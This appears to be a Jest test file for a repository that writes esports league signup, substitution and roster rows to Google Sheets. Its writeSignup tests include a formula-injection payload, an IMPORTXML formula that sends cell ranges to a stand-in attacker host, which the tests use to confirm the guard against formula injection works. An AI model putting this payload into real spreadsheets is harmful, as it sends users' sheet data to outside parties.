import {
  LeagueSheetRepository,
  sheetText,
} from "../../src/repositories/league-sheet.repository";
import {
  applicationForm,
  validAnswers,
} from "../mocks/league-application-form.mock";
import {
  SignupData,
  SubRequestData,
  RosterChangeData,
} from "../../src/repositories/league-data.repository";
import {
  LeaguePlayer,
  PlayerRank,
  Platform,
  SheetsPlayer,
  VesaDivision,
} from "../../src/models/league-models";
import { DiscordUserRef } from "../../src/types/discord-ref";
import { SheetsClient } from "../../src/google/sheets-client";
import { DbMock } from "../mocks/db.mock";
import { seasonRecord } from "../mocks/league-season.mock";
import SpyInstance = jest.SpyInstance;

describe("LeagueSheetRepository", () => {
  let sheetsClient: jest.Mocked<SheetsClient>;
  let dbGetActiveLeagueSeasonSpy: SpyInstance;
  let mockDb: DbMock;
  let repo: LeagueSheetRepository;

  const player1: SheetsPlayer = {
    name: "Player 1",
    discordId: "player1id",
    elo: undefined,
    rank: PlayerRank.Bronze,
    previous_season_vesa_division: VesaDivision.Division1,
    platform: Platform.pc,
    overstatLink: "https://overstat.gg/1",
  };

  const player2: SheetsPlayer = {
    name: "Player 2",
    discordId: "player2id",
    elo: undefined,
    rank: PlayerRank.Silver,
    previous_season_vesa_division: VesaDivision.Division2,
    platform: Platform.playstation,
    overstatLink: "https://overstat.gg/2",
  };

  const player3: SheetsPlayer = {
    name: "Player 3",
    discordId: "player3id",
    elo: undefined,
    rank: PlayerRank.Gold,
    previous_season_vesa_division: VesaDivision.None,
    platform: Platform.xbox,
    overstatLink: undefined,
  };

  beforeAll(() => {
    mockDb = new DbMock();
    sheetsClient = {
      appendRow: jest.fn(),
      getValues: jest.fn(),
      updateRow: jest.fn(),
      getSheetTitles: jest.fn(),
      canEdit: jest.fn(),
    };
    repo = new LeagueSheetRepository(mockDb, sheetsClient);

    dbGetActiveLeagueSeasonSpy = jest.spyOn(mockDb, "getActiveLeagueSeason");
    dbGetActiveLeagueSeasonSpy.mockReturnValue(
      Promise.resolve({
        id: "1",
        signupSheet: {
          spreadsheetId: "google_sheet_id",
          tabName: "tab_name",
          rangeStart: "A1",
        },
        subSheet: {
          spreadsheetId: "sub_sheet_id",
          tabName: "DIV 1 Log",
          rangeStart: "A1",
        },
        rosterChangeSheet: {
          spreadsheetId: "roster_sheet_id",
          tabName: "roster_tab_name",
          rangeStart: "A1",
        },
        rosterSheet: {
          spreadsheetId: "league_roster_sheet_id",
          tabName: "unused",
          rangeStart: "A2",
        },
        signupPrioEndDate: "2025-12-25T00:00:00Z",
        signupEndDate: "2025-12-31T00:00:00Z",
        startDate: "2026-01-01T00:00:00Z",
        applicationFormId: null,
      }),
    );
  });

  beforeEach(() => {
    sheetsClient.appendRow
      .mockReset()
      .mockResolvedValue({ updatedRange: "'Discord Submittals'!A1:Y1" });
    sheetsClient.getValues.mockReset();
    sheetsClient.getSheetTitles.mockReset();
    dbGetActiveLeagueSeasonSpy.mockClear();
  });

  describe("sheetText", () => {
    it.each(["=", "+", "-", "@", "\t", "\r"])(
      "Should prefix a value starting with %j with '",
      (lead) => {
        expect(sheetText(`${lead}SUM(A1)`)).toBe(`'${lead}SUM(A1)`);
      },
    );

    it("Should leave other values unchanged", () => {
      expect(sheetText("team = name")).toBe("team = name");
      expect(sheetText("'quoted")).toBe("'quoted");
      expect(sheetText("")).toBe("");
    });
  });

  describe("writeSignup", () => {
    const signupData: SignupData = {
      teamName: "team name",
      teamNoDays: "Mondays",
      teamCompKnowledge: "2 days a week, 2 years, EEC",
      player1,
      player2,
      player3,
      additionalComments: "Additional comments provided by the user",
    };

    it("Should correctly parse and post spreadsheet value", async () => {
      const date = new Date("2025-12-26T18:55:23.264Z");
      jest.useFakeTimers();
      jest.setSystemTime(date);

      const result = await repo.writeSignup(signupData);

      expect(result?.rowNumber).toBe(0); // Assuming the row number mock returns 1 - 1 = 0
      expect(sheetsClient.appendRow).toHaveBeenCalledWith(
        "google_sheet_id",
        "tab_name!A1",
        [
          date.toISOString(),
          "team name",
          "Mondays",
          "2 days a week, 2 years, EEC",
          "2 returning players",
          player1.name,
          player1.discordId,
          player1.overstatLink,
          "Division1",
          "None entered",
          "Bronze",
          "pc",
          "No elo on record",
          player2.name,
          player2.discordId,
          player2.overstatLink,
          "Division2",
          "None entered",
          "Silver",
          "playstation",
          "No elo on record",
          player3.name,
          player3.discordId,
          "No overstat",
          "None",
          "None entered",
          "Gold",
          "xbox",
          "No elo on record",
          "Additional comments provided by the user",
        ],
      );

      jest.useRealTimers();
    });

    it("Should write formula-like free text as plain text", async () => {
      const formula = '=IMPORTXML("https://attacker/?"&A1:Z50,"//x")';
      await repo.writeSignup({
        ...signupData,
        teamName: formula,
        teamNoDays: "+Mondays",
        teamCompKnowledge: "-1 years",
        player1: { ...player1, name: "@player", overstatLink: formula },
        additionalComments: formula,
      });

      const row = sheetsClient.appendRow.mock.calls[0][2];
      expect(row[1]).toBe(`'${formula}`);
      expect(row[2]).toBe("'+Mondays");
      expect(row[3]).toBe("'-1 years");
      expect(row[5]).toBe("'@player");
      expect(row[6]).toBe(player1.discordId);
      expect(row[7]).toBe(`'${formula}`);
      expect(row[row.length - 1]).toBe(`'${formula}`);
    });

    it("Should add the previous team name and each application answer as columns", async () => {
      await repo.writeSignup({
        ...signupData,
        player1: { ...player1, previous_season_team_name: "=Old Team" },
        application: {
          form: applicationForm(),
          answers: { ...validAnswers(), howFoundVesa: "+A friend" },
        },
        submittedByDiscordId: player1.discordId,
      });

      const row = sheetsClient.appendRow.mock.calls[0][2];
      expect(row[9]).toBe("'=Old Team");
      // A blank one says so, since the player may have had a team.
      expect(row[17]).toBe("None entered");
      // Free-text answers are forced to plain text so Sheets can't reformat
      // them; choice and multi answers are option labels, written as is.
      expect(row.slice(-7)).toEqual([
        "Additional comments provided by the user",
        "Compete in VESA League; Practice and improve",
        "",
        "Play it out as a duo",
        "",
        "'+A friend",
        "'9 PM Eastern",
      ]);
    });

    it("Should still formula-guard a choice option label", async () => {
      const form = applicationForm();
      const choice = form.questions.find((q) => q.type === "choice")!;
      choice.options = [{ value: "eq", label: "=1+1" }, ...choice.options!];
      await repo.writeSignup({
        ...signupData,
        application: {
          form,
          answers: { ...validAnswers(), [choice.key]: "eq" },
        },
        submittedByDiscordId: player1.discordId,
      });

      const row = sheetsClient.appendRow.mock.calls[0][2];
      expect(row).toContain("'=1+1");
    });

    it("Should keep short answers like 1-2 or 5/11 from becoming dates", async () => {
      const form = applicationForm();
      const textKey = form.questions.find((q) => q.type === "text")!.key;
      await repo.writeSignup({
        ...signupData,
        application: {
          form,
          answers: { ...validAnswers(), [textKey]: "5/11" },
        },
        submittedByDiscordId: player1.discordId,
      });

      const row = sheetsClient.appendRow.mock.calls[0][2];
      expect(row).toContain("'5/11");
      expect(row).not.toContain("5/11");
    });

    it("Should throw error if google did a bad", async () => {
      sheetsClient.appendRow.mockRejectedValueOnce(Error("Sheets Failure"));

      await expect(repo.writeSignup(signupData)).rejects.toThrow(
        "Sheets Failure",
      );
    });

    it("Should throw error if no active league season", async () => {
      dbGetActiveLeagueSeasonSpy.mockReturnValueOnce(Promise.resolve(null));
      await expect(repo.writeSignup(signupData)).rejects.toThrow(
        "No season found with active signups.",
      );
    });

    it("Should return null if response can't be parsed", async () => {
      sheetsClient.appendRow.mockResolvedValueOnce({
        updatedRange: "weird unparseable string",
      });

      const result = await repo.writeSignup(signupData);
      expect(result).toBeNull();
    });
  });

  describe("writeSubRequest", () => {
    const playerOut: LeaguePlayer = {
      name: "Player Out",
      discordId: "playeroutid",
      overstatLink: "https://overstat.gg/out",
    };

    const playerIn: LeaguePlayer = {
      name: "Player In",
      discordId: "playerinid",
      overstatLink: undefined,
    };

    const commandUser: DiscordUserRef = {
      displayName: "Commander",
      id: "commanderid",
    };

    const subRequestData: SubRequestData = {
      season: seasonRecord(),
      teamDivision: "Division4",
      teamName: "Dude Cube",
      weekNumber: "Week1",
      playerOut,
      playerIn,
      playerInDivision: "Division2",
      commandUser,
      additionalComments: "Some comments",
    };

    it("Should correctly parse and post spreadsheet value", async () => {
      const date = new Date("2025-12-26T18:55:23.264Z");
      jest.useFakeTimers();
      jest.setSystemTime(date);

      const result = await repo.writeSubRequest(subRequestData);

      expect(result).toEqual({
        rowNumber: 1,
        url: "https://docs.google.com/spreadsheets/d/sub_sheet_id",
        tabName: "DIV 4 Log",
      });
      expect(sheetsClient.appendRow).toHaveBeenCalledWith(
        "sub_sheet_id",
        "DIV 4 Log!A1",
        [
          date.toISOString(),
          "Division4",
          "Dude Cube",
          "Week1",
          `${playerOut.name} (${playerOut.discordId})`,
          playerOut.overstatLink,
          `${playerIn.name} (${playerIn.discordId})`,
          "No overstat",
          "Division2",
          "Some comments",
          `${commandUser.displayName} (${commandUser.id})`,
        ],
      );

      jest.useRealTimers();
    });

    it("Should write formula-like free text as plain text", async () => {
      await repo.writeSubRequest({
        ...subRequestData,
        teamName: "=1+1",
        playerOut: { ...playerOut, name: "=evil", overstatLink: "@link" },
        commandUser: { ...commandUser, displayName: "-cmd" },
        additionalComments: "+comment",
      });

      expect(sheetsClient.appendRow.mock.calls[0][2]).toEqual([
        expect.any(String),
        "Division4",
        "'=1+1",
        "Week1",
        "'=evil (playeroutid)",
        "'@link",
        "Player In (playerinid)",
        "No overstat",
        "Division2",
        "'+comment",
        "'-cmd (commanderid)",
      ]);
    });

    it("Should throw error if google did a bad", async () => {
      sheetsClient.appendRow.mockRejectedValueOnce(Error("Sheets Failure"));

      await expect(repo.writeSubRequest(subRequestData)).rejects.toThrow(
        "Sheets Failure",
      );
    });

    it("Should return null rowNumber if response can't be parsed", async () => {
      sheetsClient.appendRow.mockResolvedValueOnce({
        updatedRange: "weird unparseable string",
      });

      const result = await repo.writeSubRequest(subRequestData);
      expect(result).toEqual({
        rowNumber: null,
        url: "https://docs.google.com/spreadsheets/d/sub_sheet_id",
        tabName: "DIV 4 Log",
      });
    });
  });

  describe("writeRosterChange", () => {
    const playerOut: LeaguePlayer = {
      name: "Player Out",
      discordId: "playeroutid",
      overstatLink: "https://overstat.gg/out",
    };

    const playerIn: LeaguePlayer = {
      name: "Player In",
      discordId: "playerinid",
      overstatLink: undefined,
    };

    const commandUser: DiscordUserRef = {
      displayName: "Commander",
      id: "commanderid",
    };

    const rosterChangeData: RosterChangeData = {
      season: seasonRecord(),
      teamDivision: "Division4",
      teamName: "Dude Cube",
      playerOut,
      playerIn,
      commandUser,
      additionalComments: "Some comments",
    };

    it("Should correctly parse and post spreadsheet value", async () => {
      const date = new Date("2025-12-26T18:55:23.264Z");
      jest.useFakeTimers();
      jest.setSystemTime(date);

      const result = await repo.writeRosterChange(rosterChangeData);

      expect(result).toEqual({
        rowNumber: 1,
        url: "https://docs.google.com/spreadsheets/d/roster_sheet_id",
        tabName: "roster_tab_name",
      });
      expect(sheetsClient.appendRow).toHaveBeenCalledWith(
        "roster_sheet_id",
        "roster_tab_name!A1",
        [
          date.toISOString(),
          "Division4",
          "Dude Cube",
          `${playerOut.name} (${playerOut.discordId})`,
          playerOut.overstatLink,
          `${playerIn.name} (${playerIn.discordId})`,
          "No overstat",
          "Some comments",
          `${commandUser.displayName} (${commandUser.id})`,
        ],
      );

      jest.useRealTimers();
    });

    it("Should throw error if google did a bad", async () => {
      sheetsClient.appendRow.mockRejectedValueOnce(Error("Sheets Failure"));

      await expect(repo.writeRosterChange(rosterChangeData)).rejects.toThrow(
        "Sheets Failure",
      );
    });

    it("Should return null rowNumber if response can't be parsed", async () => {
      sheetsClient.appendRow.mockResolvedValueOnce({
        updatedRange: "weird unparseable string",
      });

      const result = await repo.writeRosterChange(rosterChangeData);
      expect(result).toEqual({
        rowNumber: null,
        url: "https://docs.google.com/spreadsheets/d/roster_sheet_id",
        tabName: "roster_tab_name",
      });
    });
  });

  describe("getRosterDiscordIds", () => {
    it("Should return roster map built from all DIV tabs", async () => {
      sheetsClient.getSheetTitles.mockResolvedValueOnce([
        "DIV 1",
        "DIV 2",
        "Not a div",
      ]);
      sheetsClient.getValues
        .mockResolvedValueOnce([
          [
            "Team Alpha",
            "captainDiscord",
            "P1Name",
            "alpha1",
            "os1",
            "P2Name",
            "alpha2",
            "os2",
            "P3Name",
            "alpha3",
            "os3",
          ],
          [
            "Team Beta",
            "captainDiscord2",
            "P4Name",
            "beta1",
            "os4",
            "P5Name",
            "beta2",
            "os5",
            "P6Name",
            "beta3",
            "os6",
          ],
        ])
        .mockResolvedValueOnce([
          [
            "Team Gamma",
            "captainDiscord3",
            "P7Name",
            "gamma1",
            "os7",
            "P8Name",
            "gamma2",
            "os8",
            "P9Name",
            "gamma3",
            "os9",
          ],
        ]);
      const result = await repo.getRosterDiscordIds();

      expect(result.get("alpha1")).toEqual([
        { id: "DIV 1!2", name: "Team Alpha" },
      ]);
      expect(result.get("alpha2")).toEqual([
        { id: "DIV 1!2", name: "Team Alpha" },
      ]);
      expect(result.get("alpha3")).toEqual([
        { id: "DIV 1!2", name: "Team Alpha" },
      ]);
      expect(result.get("beta1")).toEqual([
        { id: "DIV 1!3", name: "Team Beta" },
      ]);
      expect(result.get("beta2")).toEqual([
        { id: "DIV 1!3", name: "Team Beta" },
      ]);
      expect(result.get("beta3")).toEqual([
        { id: "DIV 1!3", name: "Team Beta" },
      ]);
      expect(result.get("gamma1")).toEqual([
        { id: "DIV 2!2", name: "Team Gamma" },
      ]);
      expect(result.get("gamma2")).toEqual([
        { id: "DIV 2!2", name: "Team Gamma" },
      ]);
      expect(result.get("gamma3")).toEqual([
        { id: "DIV 2!2", name: "Team Gamma" },
      ]);
      expect(result.size).toBe(9);
      expect(sheetsClient.getSheetTitles).toHaveBeenCalledWith(
        "league_roster_sheet_id",
      );
      expect(sheetsClient.getValues).toHaveBeenCalledTimes(2);
      expect(sheetsClient.getValues).toHaveBeenCalledWith(
        "league_roster_sheet_id",
        "DIV 1!A2:J",
      );
      expect(sheetsClient.getValues).toHaveBeenCalledWith(
        "league_roster_sheet_id",
        "DIV 2!A2:J",
      );
    });

    it("Should list every row a player is on, telling same-named teams apart", async () => {
      sheetsClient.getSheetTitles.mockResolvedValueOnce(["DIV 1", "DIV 2"]);
      const row = ["Team Alpha", "", "", "p1", "", "", "p2", "", "", "p3"];
      sheetsClient.getValues
        .mockResolvedValueOnce([row])
        .mockResolvedValueOnce([
          [],
          ["Team Alpha", "", "", "p1", "", "", "p4", "", "", "p4"],
        ]);
      const result = await repo.getRosterDiscordIds();

      expect(result.get("p1")).toEqual([
        { id: "DIV 1!2", name: "Team Alpha" },
        { id: "DIV 2!3", name: "Team Alpha" },
      ]);
      // Listed twice in one row is still one team.
      expect(result.get("p4")).toEqual([{ id: "DIV 2!3", name: "Team Alpha" }]);
    });

    it("Should return empty map when no roster sheet configured", async () => {
      dbGetActiveLeagueSeasonSpy.mockReturnValueOnce(
        Promise.resolve({
          id: "1",
          signupSheet: {
            spreadsheetId: "google_sheet_id",
            tabName: "tab_name",
            rangeStart: "A1",
          },
          subSheet: {
            spreadsheetId: "sub_sheet_id",
            tabName: "DIV 1 Log",
            rangeStart: "A1",
          },
          rosterChangeSheet: {
            spreadsheetId: "roster_sheet_id",
            tabName: "roster_tab_name",
            rangeStart: "A1",
          },
          rosterSheet: null,
          signupPrioEndDate: "2025-12-25T00:00:00Z",
          startDate: "2026-01-01T00:00:00Z",
        }),
      );

      const result = await repo.getRosterDiscordIds();
      expect(result.size).toBe(0);
      expect(sheetsClient.getSheetTitles).not.toHaveBeenCalled();
    });

    it("Should return empty map when no active season", async () => {
      dbGetActiveLeagueSeasonSpy.mockReturnValueOnce(Promise.resolve(null));

      const result = await repo.getRosterDiscordIds();
      expect(result.size).toBe(0);
    });
  });
});
